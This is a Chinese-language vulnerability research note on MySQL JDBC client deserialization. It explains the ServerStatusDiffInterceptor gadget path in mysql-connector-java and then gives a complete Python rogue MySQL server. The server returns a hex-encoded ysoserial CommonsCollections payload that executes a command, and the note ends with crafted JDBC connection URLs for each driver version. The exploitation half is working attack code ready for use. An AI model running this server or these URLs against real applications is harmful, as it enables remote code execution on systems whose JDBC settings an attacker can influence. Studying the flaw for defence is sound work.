---
title: "Mysql jdbc反序列化"
slug: br1nged9hldyaru6
doc_id: 273618344
category: "漏洞研究"
path: "漏洞研究 / 组件 / jdbc"
created: 2026-06-12 08:48
updated: 2026-07-08 11:32
words: 15323
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/br1nged9hldyaru6
---
# jdbc基础
先简单过一下jdbc基础的东西

<font style="color:rgb(80, 80, 92);">JDBC 对数据库的操作一般有以下步骤</font>

+ <font style="color:rgb(80, 80, 92);">导入包：要求您包含包含数据库编程所需的 JDBC 类的软件包。通常，使用</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">import java.sql.*</font>`<font style="color:rgb(80, 80, 92);"> </font><font style="color:rgb(80, 80, 92);">就足够了。</font>
+ <font style="color:rgb(80, 80, 92);">注册 JDBC 驱动程序：要求您初始化驱动程序，以便您可以打开与数据库的通信通道。</font>
+ <font style="color:rgb(80, 80, 92);">建立连接：需要使用</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">* DriverManager.getConnection ()*</font>`<font style="color:rgb(80, 80, 92);"> </font><font style="color:rgb(80, 80, 92);">方法来创建一个 Connection 对象，该对象表示与数据库服务器的物理连接。要创建新的数据库，在准备数据库 URL 时，无需提供任何数据库名称，如下面的示例所述。</font>
+ <font style="color:rgb(80, 80, 92);">执行查询：需要使用 Statement 类型的对象来构建 SQL 语句并将其提交到数据库。</font>
+ <font style="color:rgb(80, 80, 92);">清理：需要显式关闭所有数据库资源，而不是依赖 JVM 的垃圾回收。</font>

<font style="color:rgb(80, 80, 92);">例如创建一个数据库</font>

**<font style="color:rgb(80, 80, 92);">JAVA</font>**

| ```plain // 步骤 1. 导入所需的软件包 import java.sql.*;  public class JDBCExample {    // JDBC 驱动程序名称和数据库 URL    static final String JDBC_DRIVER = "com.mysql.jdbc.Driver";      static final String DB_URL = "jdbc:mysql://localhost/";     //  数据库凭证    static final String USER = "username";    static final String PASS = "password";        public static void main(String[] args) {    Connection conn = null;    Statement stmt = null;    try{       // 步骤 2：注册 JDBC 驱动程序       Class.forName("com.mysql.jdbc.Driver");        // 步骤 3：建立连接       System.out.println("Connecting to database...");       conn = DriverManager.getConnection(DB_URL, USER, PASS);        // 步骤 4：执行查询       System.out.println("Creating database...");       stmt = conn.createStatement();              String sql = "CREATE DATABASE STUDENTS";       stmt.executeUpdate(sql);       System.out.println("Database created successfully...");    }catch(SQLException se){       // 处理 JDBC 错误       se.printStackTrace();    }catch(Exception e){       // 处理 Class.forName 的错误       e.printStackTrace();    }finally{       // 用于关闭资源       try{          if(stmt!=null)             stmt.close();       }catch(SQLException se2){              }       try{          if(conn!=null)             conn.close();       }catch(SQLException se){          se.printStackTrace();       }    }// 结束 try    System.out.println("Goodbye!"); }// 结束 main }// 结束 JDBCExample ```  |
| --- |


<font style="color:rgb(80, 80, 92);">这一个 MySQL-JDBC 的漏洞简单来说就是 MySQL 对服务器的请求过程利用</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1781254300359-3a8c4fdd-70d8-4a0d-9e51-e75cd45c7ff5.png)<font style="color:rgb(80, 80, 92);">正常的命令执行得到结果后就结束了，但是如果响应的结果是一个恶意的 poc 并且在后续过程中进行了反序列化，那么就可以用来执行任意命令了</font>

<font style="color:rgb(80, 80, 92);"></font>

# <font style="color:rgb(80, 80, 92);">漏洞分析</font>
<font style="color:rgb(80, 80, 92);">如果攻击者能够控制 JDBC 连接设置项，那么就可以通过设置其指向恶意 MySQL 服务器进行</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">ObjectInputStream.readObject()</font>`<font style="color:rgb(80, 80, 92);"> </font><font style="color:rgb(80, 80, 92);">的反序列化攻击从而 RCE。</font>

<font style="color:rgb(80, 80, 92);">具体点说，就是通过 JDBC 连接 MySQL 服务端时，会有几个内置的 SQL 查询语句要执行，其中两个查询的结果集在 MySQL 客户端被处理时会调用</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">ObjectInputStream.readObject()</font>`<font style="color:rgb(80, 80, 92);"> </font><font style="color:rgb(80, 80, 92);">进行反序列化操作。如果攻击者搭建恶意 MySQL 服务器来控制这两个查询的结果集，并且攻击者可以控制 JDBC 连接设置项，那么就能触发 MySQL JDBC 客户端反序列化漏洞。</font>

<font style="color:rgb(80, 80, 92);">可被利用的两条查询语句：</font>

+ <font style="color:rgb(80, 80, 92);">SHOW SESSION STATUS</font>
+ <font style="color:rgb(80, 80, 92);">SHOW COLLATION</font>

<font style="color:rgb(80, 80, 92);"></font>

## <font style="color:rgb(80, 80, 92);">调试分析</font>
先把依赖导入到项目中

```plain
<dependency>  
  <groupId>commons-collections</groupId>  
  <artifactId>commons-collections</artifactId>  
  <version>3.2.1</version>  
</dependency>  
<dependency>  
  <groupId>mysql</groupId>  
  <artifactId>mysql-connector-java</artifactId>  
  <version>8.0.13</version>  
</dependency>
```

Mysql客户端的com.mysql.cj.jdbc.result.ResultSetImpl#getObject()方法会在处理结果集的时候自动调用，并且getObject方法还调用了readObject方法，这正式整条链子的入口类

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1781254622254-51d007f6-f40f-4783-a2bd-b1a6db0e157d.png)<font style="color:rgb(80, 80, 92);">JDBC 通过 MySQL 数据库查询数据会返回一个结果集，将查询到的结果返回给程序，并将结果封装在</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">ResultSetImpl</font>`<font style="color:rgb(80, 80, 92);"> </font><font style="color:rgb(80, 80, 92);">这个类中。</font>

<font style="color:rgb(80, 80, 92);">所以这个类不满足</font>**<font style="color:rgb(80, 80, 92);">用户可控输入</font>**<font style="color:rgb(80, 80, 92);">这一点，所以我们应该要去找谁调用了</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">ResultSetImpl#getObject()</font>`

找到com.mysql.cj.jdbc.util.ResultSetUtil这个类，调用了`<font style="color:rgb(83, 83, 96);">ResultSetImpl#getObject()</font>`<font style="color:rgb(83, 83, 96);"> </font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1781254877970-f4bb63a4-84b5-4c99-a455-ba42576966c2.png)

但这个类的输入依旧不可控，继续往上找，找到com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor#populateMapWithSessionStatusValues方法

`<font style="color:rgb(83, 83, 96);">ServerStatusDiffInterceptor</font>`<font style="color:rgb(80, 80, 92);"> 是一个拦截器，在 JDBC URL 中设定属性 </font>`<font style="color:rgb(83, 83, 96);">queryInterceptors</font>`<font style="color:rgb(80, 80, 92);"> 为 </font>`<font style="color:rgb(83, 83, 96);">ServerStatusDiffInterceptor</font>`<font style="color:rgb(80, 80, 92);"> 时，执行查询语句会调用拦截器的 preProcess 和 postProcess 方法，这是一个自动执行的过程，我们可以把它作为利用链头。</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1781255027797-80ca1b1d-b1ea-45ff-b629-0595b773d0ed.png)

看一下com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor#populateMapWithSessionStatusValues这个方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1781255077389-a262ba6e-c65f-460a-803a-7585760a537e.png)<font style="color:rgb(80, 80, 92);">先建立了 JDBC 的连接，并创建查询，查询语句是 </font>`<font style="color:rgb(83, 83, 96);">SHOW SESSION STATUS</font>`<font style="color:rgb(80, 80, 92);">，接着调用 </font>`<font style="color:rgb(83, 83, 96);">ResultSetUtil.resultSetToMap</font>`<font style="color:rgb(80, 80, 92);">，完成查询并封装查询结果。</font>

<font style="color:rgb(80, 80, 92);"></font>

## <font style="color:rgb(80, 80, 92);">漏洞利用</font>
原理很好分析，下面我们主要来看一下如何去利用，网上是直接利用python脚本进行打的

```plain
import socket
import binascii
import os

greeting_data="4a0000000a352e372e31390008000000463b452623342c2d00fff7080200ff811500000000000000000000032851553e5c23502c51366a006d7973716c5f6e61746976655f70617373776f726400"
response_ok_data="0700000200000002000000"

def receive_data(conn):
    data = conn.recv(1024)
    print("[*] Receiveing the package : {}".format(data))
    return str(data).lower()

def send_data(conn,data):
    print("[*] Sending the package : {}".format(data))
    conn.send(binascii.a2b_hex(data))

def get_payload_content():
    #file文件的内容使用ysoserial生成的 使用规则  java -jar ysoserial [common7那个]  "calc" > a 
    file= r'a'
    if os.path.isfile(file):
        with open(file, 'rb') as f:
            payload_content = str(binascii.b2a_hex(f.read()),encoding='utf-8')
        print("open successs")

    else:
        print("open false")
        #calc
        payload_content='aced0005737200116a6176612e7574696c2e48617368536574ba44859596b8b7340300007870770c000000023f40000000000001737200346f72672e6170616368652e636f6d6d6f6e732e636f6c6c656374696f6e732e6b657976616c75652e546965644d6170456e7472798aadd29b39c11fdb0200024c00036b65797400124c6a6176612f6c616e672f4f626a6563743b4c00036d617074000f4c6a6176612f7574696c2f4d61703b7870740003666f6f7372002a6f72672e6170616368652e636f6d6d6f6e732e636f6c6c656374696f6e732e6d61702e4c617a794d61706ee594829e7910940300014c0007666163746f727974002c4c6f72672f6170616368652f636f6d6d6f6e732f636f6c6c656374696f6e732f5472616e73666f726d65723b78707372003a6f72672e6170616368652e636f6d6d6f6e732e636f6c6c656374696f6e732e66756e63746f72732e436861696e65645472616e73666f726d657230c797ec287a97040200015b000d695472616e73666f726d65727374002d5b4c6f72672f6170616368652f636f6d6d6f6e732f636f6c6c656374696f6e732f5472616e73666f726d65723b78707572002d5b4c6f72672e6170616368652e636f6d6d6f6e732e636f6c6c656374696f6e732e5472616e73666f726d65723bbd562af1d83418990200007870000000057372003b6f72672e6170616368652e636f6d6d6f6e732e636f6c6c656374696f6e732e66756e63746f72732e436f6e7374616e745472616e73666f726d6572587690114102b1940200014c000969436f6e7374616e7471007e00037870767200116a6176612e6c616e672e52756e74696d65000000000000000000000078707372003a6f72672e6170616368652e636f6d6d6f6e732e636f6c6c656374696f6e732e66756e63746f72732e496e766f6b65725472616e73666f726d657287e8ff6b7b7cce380200035b000569417267737400135b4c6a6176612f6c616e672f4f626a6563743b4c000b694d6574686f644e616d657400124c6a6176612f6c616e672f537472696e673b5b000b69506172616d54797065737400125b4c6a6176612f6c616e672f436c6173733b7870757200135b4c6a6176612e6c616e672e4f626a6563743b90ce589f1073296c02000078700000000274000a67657452756e74696d65757200125b4c6a6176612e6c616e672e436c6173733bab16d7aecbcd5a990200007870000000007400096765744d6574686f647571007e001b00000002767200106a6176612e6c616e672e537472696e67a0f0a4387a3bb34202000078707671007e001b7371007e00137571007e001800000002707571007e001800000000740006696e766f6b657571007e001b00000002767200106a6176612e6c616e672e4f626a656374000000000000000000000078707671007e00187371007e0013757200135b4c6a6176612e6c616e672e537472696e673badd256e7e91d7b4702000078700000000174000463616c63740004657865637571007e001b0000000171007e00207371007e000f737200116a6176612e6c616e672e496e746567657212e2a0a4f781873802000149000576616c7565787200106a6176612e6c616e672e4e756d62657286ac951d0b94e08b020000787000000001737200116a6176612e7574696c2e486173684d61700507dac1c31660d103000246000a6c6f6164466163746f724900097468726573686f6c6478703f4000000000000077080000001000000000787878'
    return payload_content

# 主要逻辑
def run():

    while 1:
        conn, addr = sk.accept()
        print("Connection come from {}:{}".format(addr[0],addr[1]))

        # 1.先发送第一个 问候报文
        send_data(conn,greeting_data)

        while True:
            # 登录认证过程模拟  1.客户端发送request login报文 2.服务端响应response_ok
            receive_data(conn)
            send_data(conn,response_ok_data)

            #其他过程
            data=receive_data(conn)
            #查询一些配置信息,其中会发送自己的 版本号
            if "session.auto_increment_increment" in data:
                _payload='01000001132e00000203646566000000186175746f5f696e6372656d656e745f696e6372656d656e74000c3f001500000008a0000000002a00000303646566000000146368617261637465725f7365745f636c69656e74000c21000c000000fd00001f00002e00000403646566000000186368617261637465725f7365745f636f6e6e656374696f6e000c21000c000000fd00001f00002b00000503646566000000156368617261637465725f7365745f726573756c7473000c21000c000000fd00001f00002a00000603646566000000146368617261637465725f7365745f736572766572000c210012000000fd00001f0000260000070364656600000010636f6c6c6174696f6e5f736572766572000c210033000000fd00001f000022000008036465660000000c696e69745f636f6e6e656374000c210000000000fd00001f0000290000090364656600000013696e7465726163746976655f74696d656f7574000c3f001500000008a0000000001d00000a03646566000000076c6963656e7365000c210009000000fd00001f00002c00000b03646566000000166c6f7765725f636173655f7461626c655f6e616d6573000c3f001500000008a0000000002800000c03646566000000126d61785f616c6c6f7765645f7061636b6574000c3f001500000008a0000000002700000d03646566000000116e65745f77726974655f74696d656f7574000c3f001500000008a0000000002600000e036465660000001071756572795f63616368655f73697a65000c3f001500000008a0000000002600000f036465660000001071756572795f63616368655f74797065000c210009000000fd00001f00001e000010036465660000000873716c5f6d6f6465000c21009b010000fd00001f000026000011036465660000001073797374656d5f74696d655f7a6f6e65000c21001b000000fd00001f00001f000012036465660000000974696d655f7a6f6e65000c210012000000fd00001f00002b00001303646566000000157472616e73616374696f6e5f69736f6c6174696f6e000c21002d000000fd00001f000022000014036465660000000c776169745f74696d656f7574000c3f001500000008a000000000020100150131047574663804757466380475746638066c6174696e31116c6174696e315f737765646973685f6369000532383830300347504c013107343139343330340236300731303438353736034f4646894f4e4c595f46554c4c5f47524f55505f42592c5354524943545f5452414e535f5441424c45532c4e4f5f5a45524f5f494e5f444154452c4e4f5f5a45524f5f444154452c4552524f525f464f525f4449564953494f4e5f42595f5a45524f2c4e4f5f4155544f5f4352454154455f555345522c4e4f5f454e47494e455f535542535449545554494f4e0cd6d0b9fab1ead7bccab1bce4062b30383a30300f52455045415441424c452d5245414405323838303007000016fe000002000000'
                send_data(conn,_payload)
                data=receive_data(conn)
            elif "show warnings" in data:
                _payload = '01000001031b00000203646566000000054c6576656c000c210015000000fd01001f00001a0000030364656600000004436f6465000c3f000400000003a1000000001d00000403646566000000074d657373616765000c210000060000fd01001f000059000005075761726e696e6704313238374b27404071756572795f63616368655f73697a6527206973206465707265636174656420616e642077696c6c2062652072656d6f76656420696e2061206675747572652072656c656173652e59000006075761726e696e6704313238374b27404071756572795f63616368655f7479706527206973206465707265636174656420616e642077696c6c2062652072656d6f76656420696e2061206675747572652072656c656173652e07000007fe000002000000'
                send_data(conn, _payload)
                data = receive_data(conn)
            if "set names" in data:
                send_data(conn, response_ok_data)
                data = receive_data(conn)
            if "set character_set_results" in data:
                send_data(conn, response_ok_data)
                data = receive_data(conn)
            if "show session status" in data:
                mysql_data = '0100000102'
                mysql_data += '1a000002036465660001630163016301630c3f00ffff0000fc9000000000'
                mysql_data += '1a000003036465660001630163016301630c3f00ffff0000fc9000000000'
                # 为什么我加了EOF Packet 就无法正常运行呢？？
                #获取payload
                payload_content=get_payload_content()
                #计算payload长度
                payload_length = str(hex(len(payload_content)//2)).replace('0x', '').zfill(4)
                payload_length_hex = payload_length[2:4] + payload_length[0:2]
                #计算数据包长度
                data_len = str(hex(len(payload_content)//2 + 4)).replace('0x', '').zfill(6)
                data_len_hex = data_len[4:6] + data_len[2:4] + data_len[0:2]
                mysql_data += data_len_hex + '04' + 'fbfc'+ payload_length_hex
                mysql_data += str(payload_content)
                mysql_data += '07000005fe000022000100'
                send_data(conn, mysql_data)
                data = receive_data(conn)
            if "show warnings" in data:
                payload = '01000001031b00000203646566000000054c6576656c000c210015000000fd01001f00001a0000030364656600000004436f6465000c3f000400000003a1000000001d00000403646566000000074d657373616765000c210000060000fd01001f00006d000005044e6f74650431313035625175657279202753484f572053455353494f4e20535441545553272072657772697474656e20746f202773656c6563742069642c6f626a2066726f6d2063657368692e6f626a73272062792061207175657279207265777269746520706c7567696e07000006fe000002000000'
                send_data(conn, payload)
            break


if __name__ == '__main__':
    HOST ='0.0.0.0'
    PORT = 3309

    sk = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    #当socket关闭后，本地端用于该socket的端口号立刻就可以被重用.为了实验的时候不用等待很长时间
    sk.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sk.bind((HOST, PORT))
    sk.listen(1)

    print("start fake mysql server listening on {}:{}".format(HOST,PORT))

    run()
```

## <font style="color:rgb(76, 76, 87);">不同 MySQL-JDBC-Driver 的 payload</font>
#### <font style="color:rgb(76, 76, 87);">8.x</font>
<font style="color:rgb(80, 80, 92);">如上述 Demo：</font>

**<font style="color:rgb(80, 80, 92);">JAVA</font>**

| ```plain "jdbc:mysql://127.0.0.1:3309/test?characterEncoding=UTF-8&serverTimezone=Asia/Shanghai" +           "&autoDeserialize=true" +       "&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor"; ```  |
| --- |


#### <font style="color:rgb(76, 76, 87);">6.x</font>
<font style="color:rgb(80, 80, 92);">属性名不同，queryInterceptors 换为 statementInterceptors</font>

**<font style="color:rgb(80, 80, 92);">JAVA</font>**

| ```plain jdbc:mysql://x.x.x.x:3306/test?autoDeserialize=true&statementInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor ```  |
| --- |


#### <font style="color:rgb(76, 76, 87);">>=5.1.11</font>
<font style="color:rgb(80, 80, 92);">包名中没有cj</font>

**<font style="color:rgb(80, 80, 92);">JAVA</font>**

| ```plain jdbc:mysql://x.x.x.x:3306/test?autoDeserialize=true&statementInterceptors=com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor ```  |
| --- |


#### <font style="color:rgb(76, 76, 87);">5.x <= 5.1.10</font>
<font style="color:rgb(80, 80, 92);">同上，但需要连接后执行查询。</font>

#### <font style="color:rgb(76, 76, 87);">5.1.29 - 5.1.40</font>
**<font style="color:rgb(80, 80, 92);">JAVA</font>**

| ```plain jdbc:mysql://x.x.x.x:3306/test?detectCustomCollations=true&autoDeserialize=true ```  |
| --- |


#### <font style="color:rgb(76, 76, 87);">5.1.28 - 5.1.19</font>
**<font style="color:rgb(80, 80, 92);">JAVA</font>**

| ```plain jdbc:mysql://127.0.0.1:3306/test?autoDeserialize=true ```  |
| --- |
